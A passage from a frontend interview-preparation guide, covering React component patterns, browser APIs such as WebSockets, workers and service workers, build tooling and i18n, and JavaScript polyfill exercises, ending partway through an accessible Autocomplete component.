- **Upload source maps** to the error tracker (privately) so minified stacks become readable.
- **Tag errors with the release/commit** so you can tell which deploy introduced them, and roll back fast.
- **Scrub PII** (emails, phone numbers, tokens) before sending; mask inputs in session replays (DPDP Act compliance in India).
- **Sample** high-volume telemetry; alert on spikes (error rate jumps after a deploy).
- Propagate a request/trace ID from frontend to backend (`traceparent`) so a support ticket can be traced end to end.

## 28.4 Interview follow-ups

**Q: What don't error boundaries catch, and how do you handle those?**
Event handler errors (try/catch), async errors (catch, or rethrow into render via state so the boundary catches them; TanStack Query's `throwOnError` does this), SSR errors (framework error pages), and errors inside the boundary itself (a parent boundary).

**Q: How do you debug a bug that only happens in production for some users?**
Check the error tracker (stack via source maps, browser/OS, release, breadcrumbs), filter by release to see if a deploy introduced it, look at session replays, reproduce with the same browser/device/locale/network, then add a test and fix. If it's severe, roll back or turn off the feature flag first.

---

# Chapter 29: Component Architecture & Design Patterns

## 29.1 Folder structure: feature-based

```
 src/
 ├── app/                    routing / app shell / providers
 ├── features/               one folder per business feature (vertical slice)
 │   ├── cart/
 │   │   ├── components/     CartDrawer.tsx, CartItem.tsx
 │   │   ├── api.ts          fetchers + query keys
 │   │   ├── hooks.ts        useCart, useAddToCart
 │   │   ├── store.ts        (if needed)
 │   │   ├── utils.ts        price calculations (pure, unit-tested)
 │   │   ├── cart.test.tsx
 │   │   └── index.ts        PUBLIC API of the feature: other features import only from here
 │   └── checkout/
 ├── components/ui/          shared, dumb, reusable: Button, Modal, Input (the design system)
 ├── lib/                    http client, formatters, analytics wrapper
 └── types/
```

Grouping by **feature** (not by file type: `components/`, `hooks/`, `reducers/` for everything) keeps related code together, makes ownership clear, and lets you delete a feature by deleting a folder. Enforce boundaries with ESLint import rules.

## 29.2 Container/presentational, and its modern form

Old pattern: "container" components fetch data; "presentational" components only render props. With hooks, the container became a **custom hook**:

```jsx
function useOrders(filters) { return useQuery({ queryKey: ['orders', filters], queryFn: () => fetchOrders(filters) }); }

function OrdersPage() {               // thin: wires data to UI
  const [filters, setFilters] = useUrlFilters();
  const { data, status } = useOrders(filters);
  return <OrdersTable status={status} orders={data?.items ?? []} onFilter={setFilters} />;
}
// OrdersTable is pure and presentational: easy to test and to show in Storybook.
```

## 29.3 Compound components (Tabs, Accordion, Select, Menu)

Components that work together and share implicit state, giving the caller full control of the markup:

```jsx
const TabsContext = createContext(null);

function Tabs({ defaultValue, value: controlled, onValueChange, children }) {
  // Supports BOTH controlled (value + onValueChange) and uncontrolled (defaultValue) usage,
  // the pattern every serious component library follows.
  const [uncontrolled, setUncontrolled] = useState(defaultValue);
  const isControlled = controlled !== undefined;
  const value = isControlled ? controlled : uncontrolled;
  const setValue = useCallback((v) => {
    if (!isControlled) setUncontrolled(v);
    onValueChange?.(v);
  }, [isControlled, onValueChange]);
  const ctx = useMemo(() => ({ value, setValue }), [value, setValue]);
  return <TabsContext value={ctx}><div className="tabs">{children}</div></TabsContext>;
}

function TabList({ children }) {
  return <div role="tablist" onKeyDown={rovingArrowKeys}>{children}</div>;
}

function Tab({ value, children }) {
  const { value: active, setValue } = useContext(TabsContext);
  const selected = active === value;
  return (
    <button
      role="tab" id={`tab-${value}`} aria-selected={selected} aria-controls={`panel-${value}`}
      tabIndex={selected ? 0 : -1}       // roving tabindex: only the active tab is in the Tab order
      onClick={() => setValue(value)}
    >{children}</button>
  );
}

function TabPanel({ value, children }) {
  const { value: active } = useContext(TabsContext);
  if (active !== value) return null;
  return <div role="tabpanel" id={`panel-${value}`} aria-labelledby={`tab-${value}`} tabIndex={0}>{children}</div>;
}

function rovingArrowKeys(e) {
  if (e.key !== 'ArrowRight' && e.key !== 'ArrowLeft') return;
  const tabs = [...e.currentTarget.querySelectorAll('[role="tab"]')];
  const i = tabs.indexOf(document.activeElement);
  const next = tabs[(i + (e.key === 'ArrowRight' ? 1 : -1) + tabs.length) % tabs.length];
  next.focus(); next.click();           // automatic activation on arrow key
}

Tabs.List = TabList; Tabs.Tab = Tab; Tabs.Panel = TabPanel;

// Usage: flexible markup, no giant config prop
<Tabs defaultValue="details">
  <Tabs.List>
    <Tabs.Tab value="details">Details</Tabs.Tab>
    <Tabs.Tab value="reviews">Reviews (120)</Tabs.Tab>
  </Tabs.List>
  <Tabs.Panel value="details"><ProductDetails /></Tabs.Panel>
  <Tabs.Panel value="reviews"><Reviews /></Tabs.Panel>
</Tabs>
```

## 29.4 Other patterns you should name and explain

| Pattern | What | When today |
|---|---|---|
| **Custom hooks** | Reuse stateful logic | Default way to share logic |
| **Render props** | `<DataTable renderRow={(row) => ...} />`: the caller controls rendering | Still useful for flexible rendering (virtual lists, headless tables) |
| **Higher-Order Components** | `withAuth(Component)` wraps and returns a component | Legacy code; replaced by hooks. Problems: wrapper hell, prop name collisions, hidden props |
| **Headless components** | Logic + a11y without styles (TanStack Table, Radix primitives, Downshift, React Aria hooks) | Design systems with custom look |
| **Controlled/uncontrolled** | `value`+`onChange` *or* `defaultValue` | Every reusable input-like component |
| **Polymorphic `as` prop / `asChild`** | `<Button as="a" href>` or Radix's `asChild` to render a different element | Design systems |
| **Slots** | `header`/`footer` props accepting elements | Layout components |
| **Provider pattern** | Context + custom hook guard | Theme, auth, feature flags |
| **State reducer** | Let callers override internal state transitions | Highly customizable library components |

## 29.5 Design systems

A design system = design tokens + a component library + guidelines + documentation (Storybook). Large Indian companies run their own (e.g. Razorpay's open-source **Blade**). Key engineering concerns: accessibility built in, theming via tokens, controlled/uncontrolled APIs, composition over props, semantic versioning and changelogs, visual regression tests (Chromatic/Playwright screenshots), and tree-shakable exports.

## 29.6 Interview follow-ups

**Q: HOC vs render props vs hooks?**
All share logic. HOCs wrap a component (wrapper hell, unclear prop sources, name clashes); render props invert rendering control (nesting "callback hell"); hooks share logic directly inside the component with explicit inputs and outputs, and compose cleanly. Hooks are the default now; render props remain useful when the *caller* must control rendering.

**Q: How would you design a reusable `<Select>` for a component library?**
Compound or headless API, controlled and uncontrolled modes, full keyboard support and ARIA (listbox pattern), typeahead, virtualization for big option lists, async options with loading state, generic typing, styling via tokens/className, forwarding refs and native props, and tests for interactions and a11y.

---

# Chapter 30: Browser APIs in Real Apps

## 30.1 Real-time in React: WebSockets and SSE

(Protocol theory is in the backend guide, Ch 22.) The React side:

```jsx
// One shared connection for the app (NOT one per component), exposed via a hook with
// subscribe/unsubscribe. Handles reconnects with exponential backoff + jitter.
function createSocket(url) {
  let ws, retries = 0, closedByUs = false;
  const listeners = new Set();

  function connect() {
    ws = new WebSocket(url);   // cookies are sent on the handshake: the server must check the Origin header
    ws.onopen = () => { retries = 0; };
    ws.onmessage = (e) => {
      let msg;
      try { msg = JSON.parse(e.data); } catch { return; }   // never trust incoming data blindly
      listeners.forEach((fn) => fn(msg));
    };
    ws.onclose = () => {
      if (closedByUs) return;
      const delay = Math.min(30_000, 1000 * 2 ** retries++) * (0.5 + Math.random() / 2);  // backoff + jitter
      setTimeout(connect, delay);   // jitter avoids every client reconnecting at the same moment after an outage
    };
  }
  connect();
  return {
    subscribe(fn) { listeners.add(fn); return () => listeners.delete(fn); },
    send(msg) { if (ws.readyState === WebSocket.OPEN) ws.send(JSON.stringify(msg)); },
    close() { closedByUs = true; ws.close(); },
  };
}

// In a component: update the TanStack Query cache from live events (server state stays in one place)
function useLiveOrderStatus(socket) {
  const qc = useQueryClient();
  useEffect(() => socket.subscribe((msg) => {
    if (msg.type === 'order.updated') {
      qc.setQueryData(['order', msg.orderId], (old) => (old ? { ...old, status: msg.status } : old));
    }
  }), [socket, qc]);
}
```

After a reconnect, **refetch** (`invalidateQueries`) because you may have missed events while disconnected. **SSE** (`new EventSource(url)`) is simpler for server→client only (notifications, live scores, LLM token streaming) and auto-reconnects.

## 30.2 IntersectionObserver, ResizeObserver, MutationObserver

- **IntersectionObserver**: lazy loading, infinite scroll, "seen" analytics, pausing videos offscreen. Far cheaper than scroll listeners plus `getBoundingClientRect`.
- **ResizeObserver**: components reacting to their own size (charts, truncation).
- **MutationObserver**: watching DOM changes made outside React (third-party widgets).

## 30.3 Web Workers: move CPU work off the main thread

```js
// worker.js
self.onmessage = (e) => {
  const { rows, query } = e.data;
  const result = rows.filter((r) => r.name.toLowerCase().includes(query));   // heavy work, no UI freeze
  self.postMessage(result);
};

// React: create once, communicate by messages (data is structured-cloned; transfer ArrayBuffers for speed)
const worker = useMemo(() => new Worker(new URL('./worker.js', import.meta.url), { type: 'module' }), []);
useEffect(() => () => worker.terminate(), [worker]);
```

Use for CSV/Excel parsing, image compression before upload, encryption, diffing, search indexes, syntax highlighting. Libraries like Comlink make workers feel like async function calls. Workers have no DOM access.

## 30.4 Service Workers and PWAs

A service worker is a script that sits between your app and the network: it can cache responses, serve offline, handle push notifications, and do background sync.

```
 page fetch ---> Service Worker ---> cache? (cache-first for static assets)
                         |-------> network (network-first for API data, fall back to cache)
                         |-------> stale-while-revalidate (show cached, update in background)
```

- Very relevant in India: flaky networks, low-end devices, data cost. Flipkart Lite (2015) was one of the earliest famous PWA case studies.
- Use **Workbox** rather than writing caching logic by hand.
- Danger: a buggy service worker can serve a **stale broken app forever**. Version caches, use `skipWaiting` carefully, show an "update available" prompt, and keep a kill-switch.
- Security: only on HTTPS; scope it narrowly; never cache authenticated API responses for shared devices without care, and clear caches on logout.

## 30.5 Storage options

| Storage | Size | Sync? | Accessible from | Use for |
|---|---|---|---|---|
| Cookies | ~4 KB each | Sent with every request | Server + JS (unless httpOnly) | Session IDs (httpOnly) |
| `localStorage` | ~5–10 MB | Synchronous (blocks the main thread) | JS, same origin, persists | Small non-sensitive prefs |
| `sessionStorage` | ~5 MB | Synchronous | One tab, cleared on close | Per-tab temporary state |
| IndexedDB | Large (quota-based) | Async | JS, workers | Offline data, big caches, drafts |
| Cache Storage | Large | Async | JS, service workers | HTTP responses for offline |

## 30.6 Other APIs worth knowing

`AbortController` (cancellation everywhere: fetch, listeners), `BroadcastChannel` (sync logout across tabs), `navigator.sendBeacon` (analytics on unload), `Page Visibility API` (pause polling in background tabs), `Clipboard API`, `Web Share API` (native share sheet on mobile: big in India for WhatsApp sharing), `Notifications/Push API`, the WebOTP API (auto-read SMS OTPs on Android with `autocomplete="one-time-code"`), `Intl` (number, date, plural and relative-time formatting, with no library).

```js
// Log out ALL tabs when the user logs out in one
const bc = new BroadcastChannel('auth');
bc.onmessage = (e) => { if (e.data === 'logout') { queryClient.clear(); window.location.assign('/login'); } };
function logout() { /* server logout... */ bc.postMessage('logout'); }
```

## 30.7 Interview follow-ups

**Q: WebSocket vs SSE vs polling for a live order-tracking page?**
SSE fits well (server → client updates, auto-reconnect, plain HTTP, works through proxies); WebSocket if you also need client → server real-time messages (chat); long polling as a fallback. Always refetch on reconnect to fill gaps.

**Q: When would you use a Web Worker?**
CPU-heavy work over ~50 ms that would block input: parsing, compression, crypto, large data transforms. Not for DOM work, and not for network I/O (that's already async).

---

# Chapter 31: Build Tooling, Monorepos, Micro-frontends & i18n

## 31.1 What a bundler does

```
 src/*.tsx  --(transform: TS/JSX -> JS via esbuild/SWC/Babel)-->
            --(resolve imports, build the module graph)-->
            --(tree shake unused exports)-->
            --(code split at dynamic import() points)-->
            --(minify, hash filenames: app.3f9a.js)-->  dist/  + source maps
```

| Tool | Notes |
|---|---|
| **Vite** | Dev: serves native ES modules, transforms on demand with esbuild → instant startup + fast HMR. Build: Rollup (moving to Rolldown, a Rust Rollup). Default for new React SPAs. |
| **webpack** | Mature, hugely configurable, still in many enterprise codebases (CRA was webpack; CRA is deprecated). |
| **Turbopack** | Rust bundler built into Next.js; default in Next 16. |
| **esbuild / SWC** | Very fast Go/Rust transformers used inside the others. |
| **Rspack** | Rust webpack-compatible bundler (used by ByteDance), for migrating webpack apps. |

**HMR (Hot Module Replacement)** swaps changed modules in the running app; React Fast Refresh preserves component state while editing.

## 31.2 Environment variables and builds

- Client env vars are **inlined at build time** (`import.meta.env.VITE_API_URL`). Changing them needs a rebuild (or runtime config fetched from `/config.json`).
- Never put secrets in client env vars (Chapter 23.11).
- Build once, deploy the same artifact to staging and prod (runtime config for differences).

## 31.3 Monorepos

One repo with multiple apps/packages (web app, admin app, shared UI library, shared Zod schemas used by frontend + backend). Tools: **pnpm workspaces** + **Turborepo** or **Nx** (task caching: "only rebuild/test what changed"). Benefits: shared types end to end, atomic changes across packages. Costs: tooling complexity, CI design.

## 31.4 Micro-frontends

Splitting a frontend into independently deployed apps owned by different teams (e.g. search, cart, account at a large e-commerce company).

| Approach | How |
|---|---|
| Route-based (multiple apps behind one domain) | Simplest: `/account` and `/shop` are separate apps |
| Module Federation | Load remote components at runtime from another deployment |
| Web Components / iframes | Strong isolation, harder UX integration |

Trade-offs (interviewers want these): independent deploys and team autonomy vs duplicate dependencies (bundle size), inconsistent UX, shared state/auth complexity, versioning contracts, and harder performance budgets. **Most companies don't need micro-frontends.** A well-structured monorepo usually beats them until you have many teams.

## 31.5 Internationalization (i18n)

India has 22 scheduled languages. Hindi, Tamil, Telugu, Bengali, Marathi and others matter for consumer apps.

- Use a library (`react-i18next`, `next-intl`, FormatJS) with message keys and **ICU message format** for plurals/gender:
  `"{count, plural, =0 {No items} one {# item} other {# items}}"`
- Format numbers/currency/dates with `Intl` and the user's locale: `new Intl.NumberFormat('hi-IN', { style: 'currency', currency: 'INR' })`.
- Fonts that support Indic scripts (Noto Sans Devanagari, etc.), and text expansion (German/Tamil strings are often longer): don't fix widths.
- RTL support (Urdu, Arabic): CSS logical properties (`margin-inline-start` instead of `margin-left`), `dir="rtl"`.
- Load translations per locale and per route (don't ship all languages in the bundle).
- Never concatenate translated fragments (`t('hello') + name`): word order differs between languages. Use placeholders.

## 31.6 Interview follow-ups

**Q: Why is Vite's dev server fast?**
It doesn't bundle in dev: it serves source files as native ES modules and transforms each one on request with esbuild, and pre-bundles dependencies once. Startup doesn't depend on app size, and HMR only re-processes the changed module.

**Q: When would you choose micro-frontends?**
When many independent teams need to deploy separately and organizational scaling is the bottleneck. Otherwise, the costs (bundle duplication, UX inconsistency, integration complexity) outweigh the benefits; a modular monorepo is usually better.

---


# Part G: Cracking the Interviews

# Chapter 32: JavaScript Polyfills & Output Questions

Most Indian frontend interview loops open with a JS round: "implement X from scratch" and "what does this print?". Practice writing these **without autocomplete**, explaining as you go, and handling edge cases.

## 32.1 Debounce (with leading/trailing and cancel)

```js
function debounce(fn, wait = 300, { leading = false, trailing = true } = {}) {
  let timer = null;
  let lastArgs = null, lastThis = null;   // args waiting for the trailing call

  function debounced(...args) {
    const startOfBurst = timer === null;  // no timer pending = the first call of a new burst
    clearTimeout(timer);                  // every call restarts the quiet period

    if (leading && startOfBurst) {
      fn.apply(this, args);               // leading edge: run immediately
    } else {
      lastArgs = args;                    // remember the LATEST call for the trailing edge
      lastThis = this;                    // preserve `this` for method usage
    }

    timer = setTimeout(() => {
      timer = null;
      // trailing edge: only if there was a call that the leading edge didn't already handle
      if (trailing && lastArgs) fn.apply(lastThis, lastArgs);
      lastArgs = lastThis = null;
    }, wait);
  }

  debounced.cancel = () => { clearTimeout(timer); timer = null; lastArgs = lastThis = null; };
  debounced.flush = () => {               // run the pending trailing call right now
    if (timer && lastArgs) { clearTimeout(timer); timer = null; fn.apply(lastThis, lastArgs); lastArgs = lastThis = null; }
  };
  return debounced;
}
// leading+trailing (lodash semantics): one call -> runs once (leading); a burst -> leading + trailing.
```

Simple version they usually want first:

```js
function debounce(fn, wait) {
  let t;
  return function (...args) {
    clearTimeout(t);
    t = setTimeout(() => fn.apply(this, args), wait);
  };
}
```

## 32.2 Throttle

```js
// Runs at most once per `wait` ms; guarantees a trailing call with the latest args.
function throttle(fn, wait = 200) {
  let last = 0, timer = null, pendingArgs = null, pendingThis = null;
  return function (...args) {
    const now = Date.now();
    const remaining = wait - (now - last);
    if (remaining <= 0) {                // window passed: run immediately
      clearTimeout(timer); timer = null;
      last = now;
      fn.apply(this, args);
    } else {                             // inside the window: remember the latest call for the trailing run
      pendingArgs = args; pendingThis = this;
      if (!timer) {
        timer = setTimeout(() => {
          last = Date.now(); timer = null;
          fn.apply(pendingThis, pendingArgs);
        }, remaining);
      }
    }
  };
}
```

## 32.3 Promise combinators

```js
function promiseAll(iterable) {
  return new Promise((resolve, reject) => {
    const items = Array.from(iterable);
    const results = new Array(items.length);
    let done = 0;
    if (items.length === 0) return resolve([]);           // edge case: empty -> resolves immediately
    items.forEach((item, i) => {
      Promise.resolve(item)                               // handle non-promise values too
        .then((value) => {
          results[i] = value;                             // keep ORIGINAL order, not completion order
          if (++done === items.length) resolve(results);
        })
        .catch(reject);                                   // first rejection wins (fail-fast)
    });
  });
}

function promiseAllSettled(iterable) {
  return Promise.all(Array.from(iterable, (p) =>
    Promise.resolve(p).then(
      (value) => ({ status: 'fulfilled', value }),
      (reason) => ({ status: 'rejected', reason })
    )));
}

function promiseRace(iterable) {
  return new Promise((resolve, reject) => {
    for (const p of iterable) Promise.resolve(p).then(resolve, reject);  // first to settle wins
  });
}

function promiseAny(iterable) {
  return new Promise((resolve, reject) => {
    const items = Array.from(iterable);
    const errors = new Array(items.length);
    let rejected = 0;
    if (items.length === 0) return reject(new AggregateError([], 'All promises were rejected'));
    items.forEach((p, i) => Promise.resolve(p).then(resolve, (err) => {
      errors[i] = err;
      if (++rejected === items.length) reject(new AggregateError(errors, 'All promises were rejected'));
    }));
  });
}
```

## 32.4 Concurrency limiter, retry with backoff, timeout (real-world favourites)

```js
// Run async tasks with at most `limit` in flight (e.g. upload 100 files, 3 at a time).
async function runWithLimit(tasks, limit = 3) {
  const results = new Array(tasks.length);
  let next = 0;
  async function worker() {
    while (next < tasks.length) {
      const i = next++;                       // safe: JS is single-threaded between awaits
      try { results[i] = { status: 'fulfilled', value: await tasks[i]() }; }
      catch (reason) { results[i] = { status: 'rejected', reason }; }
    }
  }
  await Promise.all(Array.from({ length: Math.min(limit, tasks.length) }, worker));
  return results;
}

async function retry(fn, { retries = 3, base = 300 } = {}) {
  for (let attempt = 0; ; attempt++) {
    try { return await fn(); }
    catch (err) {
      if (attempt >= retries || (err.status && err.status < 500)) throw err;   // don't retry 4xx
      const delay = base * 2 ** attempt * (0.5 + Math.random() / 2);          // exponential backoff + jitter
      await new Promise((r) => setTimeout(r, delay));
    }
  }
}

function withTimeout(promise, ms) {
  let t;
  return Promise.race([
    promise,
    new Promise((_, reject) => { t = setTimeout(() => reject(new Error(`Timed out after ${ms}ms`)), ms); }),
  ]).finally(() => clearTimeout(t));   // don't leave the timer running
}
// For fetch, prefer real cancellation: fetch(url, { signal: AbortSignal.timeout(5000) })
```

## 32.5 A minimal Promise implementation (senior-level ask)

```js
class MyPromise {
  #state = 'pending'; #value; #handlers = [];

  constructor(executor) {
    const settle = (state, value) => {
      if (this.#state !== 'pending') return;          // settle only once
      if (state === 'fulfilled' && value && typeof value.then === 'function') {
        return value.then((v) => settle('fulfilled', v), (e) => settle('rejected', e));   // adopt thenables
      }
      this.#state = state; this.#value = value;
      this.#handlers.forEach((h) => h());
    };
    try { executor((v) => settle('fulfilled', v), (e) => settle('rejected', e)); }
    catch (e) { settle('rejected', e); }
  }

  then(onFulfilled, onRejected) {
    return new MyPromise((resolve, reject) => {
      const run = () => queueMicrotask(() => {        // callbacks are ALWAYS async (microtask)
        const cb = this.#state === 'fulfilled' ? onFulfilled : onRejected;
        if (typeof cb !== 'function') {               // pass-through when no handler given
          return this.#state === 'fulfilled' ? resolve(this.#value) : reject(this.#value);
        }
        try { resolve(cb(this.#value)); } catch (e) { reject(e); }   // chaining
      });
      if (this.#state === 'pending') this.#handlers.push(run); else run();
    });
  }
  catch(onRejected) { return this.then(undefined, onRejected); }
  finally(fn) { return this.then((v) => { fn(); return v; }, (e) => { fn(); throw e; }); }
  static resolve(v) { return v instanceof MyPromise ? v : new MyPromise((r) => r(v)); }
  static reject(e) { return new MyPromise((_, r) => r(e)); }
}
```

## 32.6 `call`, `apply`, `bind`

```js
Function.prototype.myCall = function (ctx, ...args) {
  ctx = ctx ?? globalThis;                 // null/undefined -> global (non-strict semantics)
  ctx = Object(ctx);                       // box primitives so we can attach a property
  const key = Symbol('fn');                // unique key: no collision with existing props
  ctx[key] = this;                         // `this` is the function being called
  try { return ctx[key](...args); }        // calling as a method sets `this` = ctx
  finally { delete ctx[key]; }
};

Function.prototype.myApply = function (ctx, args = []) { return this.myCall(ctx, ...args); };

Function.prototype.myBind = function (ctx, ...preset) {
  const fn = this;
  function bound(...later) {
    // If called with `new`, `this` is the new instance: bind's ctx is ignored (spec behaviour)
    return this instanceof bound ? new fn(...preset, ...later) : fn.apply(ctx, [...preset, ...later]);
  }
  bound.prototype = Object.create(fn.prototype);
  return bound;
};
```

## 32.7 Array methods

```js
Array.prototype.myMap = function (cb, thisArg) {
  const out = new Array(this.length);
  for (let i = 0; i < this.length; i++) {
    if (i in this) out[i] = cb.call(thisArg, this[i], i, this);   // skip holes in sparse arrays, like the spec
  }
  return out;
};

Array.prototype.myFilter = function (cb, thisArg) {
  const out = [];
  for (let i = 0; i < this.length; i++) if (i in this && cb.call(thisArg, this[i], i, this)) out.push(this[i]);
  return out;
};

Array.prototype.myReduce = function (cb, ...init) {
  let i = 0, acc;
  if (init.length) acc = init[0];
  else {                                            // no initial value: use the first present element
    while (i < this.length && !(i in this)) i++;
    if (i >= this.length) throw new TypeError('Reduce of empty array with no initial value');
    acc = this[i++];
  }
  for (; i < this.length; i++) if (i in this) acc = cb(acc, this[i], i, this);
  return acc;
};

function flat(arr, depth = 1) {
  return depth < 1 ? arr.slice() : arr.reduce((acc, x) => acc.concat(Array.isArray(x) ? flat(x, depth - 1) : x), []);
}
```

## 32.8 Deep clone, deep equal, memoize, curry

```js
function deepClone(value, seen = new WeakMap()) {
  if (value === null || typeof value !== 'object') return value;   // primitives & functions as-is
  if (seen.has(value)) return seen.get(value);                     // handle circular references
  if (value instanceof Date) return new Date(value);
  if (value instanceof RegExp) return new RegExp(value.source, value.flags);
  if (value instanceof Map) {
    const m = new Map(); seen.set(value, m);
    value.forEach((v, k) => m.set(deepClone(k, seen), deepClone(v, seen)));
    return m;
  }
  if (value instanceof Set) {
    const s = new Set(); seen.set(value, s);
    value.forEach((v) => s.add(deepClone(v, seen)));
    return s;
  }
  const out = Array.isArray(value) ? [] : Object.create(Object.getPrototypeOf(value));
  seen.set(value, out);
  for (const key of Reflect.ownKeys(value)) out[key] = deepClone(value[key], seen);  // includes symbol keys
  return out;
}

function deepEqual(a, b) {
  if (Object.is(a, b)) return true;
  if (typeof a !== 'object' || typeof b !== 'object' || a === null || b === null) return false;
  if (Array.isArray(a) !== Array.isArray(b)) return false;
  const ka = Object.keys(a), kb = Object.keys(b);
  if (ka.length !== kb.length) return false;
  return ka.every((k) => Object.prototype.hasOwnProperty.call(b, k) && deepEqual(a[k], b[k]));
}

function memoize(fn, keyFn = (...args) => JSON.stringify(args)) {
  const cache = new Map();
  return function (...args) {
    const key = keyFn(...args);
    if (cache.has(key)) return cache.get(key);
    const result = fn.apply(this, args);
    cache.set(key, result);           // in production, bound the cache (LRU) to avoid leaks
    return result;
  };
}

function curry(fn) {
  return function curried(...args) {
    return args.length >= fn.length
      ? fn.apply(this, args)
      : (...more) => curried.apply(this, [...args, ...more]);
  };
}
// curry((a, b, c) => a + b + c)(1)(2)(3) === 6, and (1, 2)(3) === 6

// Infinite currying: sum(1)(2)(3)() === 6
const sum = (a) => (b) => (b === undefined ? a : sum(a + b));
```

## 32.9 Event emitter (pub/sub)

```js
class EventEmitter {
  #events = new Map();                                  // name -> Set of listeners
  on(name, fn) {
    if (!this.#events.has(name)) this.#events.set(name, new Set());
    this.#events.get(name).add(fn);
    return () => this.off(name, fn);                    // return an unsubscribe function (nice API)
  }
  off(name, fn) { this.#events.get(name)?.delete(fn); }
  once(name, fn) {
    const off = this.on(name, (...args) => { off(); fn(...args); });
    return off;
  }
  emit(name, ...args) {
    // copy first: a listener that unsubscribes during emit must not break iteration
    [...(this.#events.get(name) ?? [])].forEach((fn) => {
      try { fn(...args); } catch (e) { console.error(e); }   // one bad listener shouldn't stop others
    });
  }
}
```

## 32.10 Output questions: patterns to master

```js
// 1. Hoisting + TDZ
console.log(a); var a = 1;          // undefined
console.log(b); let b = 1;          // ReferenceError (TDZ)
foo(); function foo() { console.log('hoisted'); }   // works: function declarations are hoisted fully
bar(); var bar = () => {};          // TypeError: bar is not a function (var hoisted as undefined)

// 2. this
const obj = {
  name: 'A',
  regular() { return this.name; },
  arrow: () => this?.name,          // arrow: `this` of the module scope -> undefined
  nested() { return [1].map(function () { return this?.name; }); },   // [undefined] (plain call)
  nestedArrow() { return [1].map(() => this.name); },                  // ['A'] (lexical this)
};
const f = obj.regular; f();         // undefined in strict mode/modules: method detached

// 3. Closures in loops: see Ch 2.2 (var -> 3 3 3, let -> 0 1 2)

// 4. Event loop: see Ch 1.5
console.log(1);
setTimeout(() => console.log(2));
Promise.resolve().then(() => { console.log(3); setTimeout(() => console.log(4)); })
  .then(() => console.log(5));
console.log(6);
// 1 6 3 5 2 4

// 5. Equality & coercion
[] == false;        // true   ([] -> '' -> 0, false -> 0)
[] == ![];          // true   (![] is false)
null == undefined;  // true;  null === undefined -> false
NaN === NaN;        // false; Number.isNaN(NaN) -> true
'5' + 3; '5' - 3;   // '53', 2
typeof null;        // 'object' (historic bug)
0.1 + 0.2 === 0.3;  // false: floating point. For money use integer paise (₹10.50 = 1050)

// 6. Object keys are strings
const k1 = {}, k2 = {};
const o = {}; o[k1] = 'a'; o[k2] = 'b';
console.log(o[k1]);                // 'b': both keys became "[object Object]". Use a Map.
```

---

# Chapter 33: The Machine Coding Round

## 33.1 What it is and how you're judged

You get 60–120 minutes to build a working UI component or mini-app (often without libraries). You're judged on:

1. **Working functionality** (core requirements first!)
2. **Code structure**: components, state shape, separation of logic
3. **Edge cases**: empty, loading, error, boundaries, rapid clicks
4. **Accessibility & keyboard** support
5. **Performance** awareness (debounce, memo, virtualization where relevant)
6. **Communication**: clarifying requirements, explaining trade-offs

### The 7-step approach

```
 1. CLARIFY (3-5 min): inputs, outputs, must-have vs nice-to-have, API shape, mobile?
 2. STATE SHAPE (2 min): write the state and derived values first; minimal and normalized
 3. COMPONENT TREE (2 min): sketch boxes
 4. CORE FLOW: get the happy path working end to end, ugly is fine
 5. EDGE CASES: empty/loading/error, boundaries, rapid input, cleanup
 6. POLISH: a11y (labels, roles, keyboard), basic CSS, extract a custom hook
 7. NARRATE: "If I had more time: tests, virtualization, caching, i18n..."
```

## 33.2 Autocomplete / typeahead (the most asked)

Requirements usually: debounce, show suggestions, keyboard navigation, highlight the match, cache results, handle races, close on outside click/Escape.

```jsx
const cache = new Map();   // module-level: survives re-renders; bound it in production (LRU)

async function fetchSuggestions(q, signal) {
  if (cache.has(q)) return cache.get(q);
  const res = await fetch(`https://dummyjson.com/products/search?q=${encodeURIComponent(q)}&limit=8`, { signal });
  if (!res.ok) throw new Error('Request failed');
  const data = await res.json();
  const items = data.products.map((p) => ({ id: p.id, label: p.title }));
  cache.set(q, items);
  return items;
}

function Highlight({ text, query }) {
  // Split on the query (escaped for regex safety) and bold the matching parts.
  // Rendering text pieces (not innerHTML) keeps this XSS-safe.
  const safe = query.replace(/[.*+?^${}()|[\]\\]/g, '\\$&');
  const parts = text.split(new RegExp(`(${safe})`, 'ig'));
  return parts.map((part, i) =>
    part.toLowerCase() === query.toLowerCase() ? <mark key={i}>{part}</mark> : <span key={i}>{part}</span>);
}

export function Autocomplete({ onSelect }) {
  const [query, setQuery] = useState('');
  const [items, setItems] = useState([]);
  const [status, setStatus] = useState('idle');     // idle | loading | success | error
  const [open, setOpen] = useState(false);
  const [active, setActive] = useState(-1);         // highlighted option index
  const debounced = useDebouncedValue(query.trim(), 300);   // Ch 9 hook
  const rootRef = useRef(null);
  const listId = useId();                           // unique, SSR-safe id for ARIA wiring

  useEffect(() => {
    if (debounced.length < 2) { setItems([]); setStatus('idle'); return; }
    const controller = new AbortController();       // cancel stale requests (race condition)
    setStatus('loading');
    fetchSuggestions(debounced.toLowerCase(), controller.signal)
      .then((res) => { setItems(res); setStatus('success'); setActive(-1); })
      .catch((e) => { if (e.name !== 'AbortError') setStatus('error'); });
    return () => controller.abort();
  }, [debounced]);

  useClickOutside(rootRef, useCallback(() => setOpen(false), []));   // Ch 9 hook

  function choose(item) {
    setQuery(item.label);
    setOpen(false);
    onSelect?.(item);
  }

  function onKeyDown(e) {
    if (!open && (e.key === 'ArrowDown' || e.key === 'ArrowUp')) { setOpen(true); return; }
    if (e.key === 'ArrowDown') { e.preventDefault(); setActive((i) => (i + 1) % Math.max(items.length, 1)); }
    else if (e.key === 'ArrowUp') { e.preventDefault(); setActive((i) => (i <= 0 ? items.length - 1 : i - 1)); }
    else if (e.key === 'Enter' && active >= 0 && items[active]) { e.preventDefault(); choose(items[active]); }
    else if (e.key === 'Escape') setOpen(false);
  }

  return (
    <div ref={rootRef} className="ac">
      <input
        role="combobox"                              // ARIA combobox pattern
        aria-expanded={open}
        aria-controls={listId}
        aria-autocomplete="list"
        aria-activedescendant={active >= 0 ? `${listId}-${active}` : undefined}
        aria-label="Search products"
        value={query}
        onChange={(e) => { setQuery(e.target.value); setOpen(true); }}
        onFocus={() => setOpen(true)}
        onKeyDown={onKeyDown}
      />
      {open && debounced.length >= 2 && (
        <ul id={listId} role="listbox" className="ac-list">
          {status === 'loading' && <li aria-live="polite">Loading…</li>}
          {status === 'error' && <li role="alert">Couldn't load suggestions</li>}
          {status === 'success' && items.length === 0 && <li>No results for “{debounced}”</li>}
          {items.map((item, i) => (
            <li
              key={item.id}
              id={`${listId}-${i}`}
              role="option"
              aria-selected={i === active}
              className={i === active ? 'active' : ''}
              onMouseEnter={() => setActive(i)}
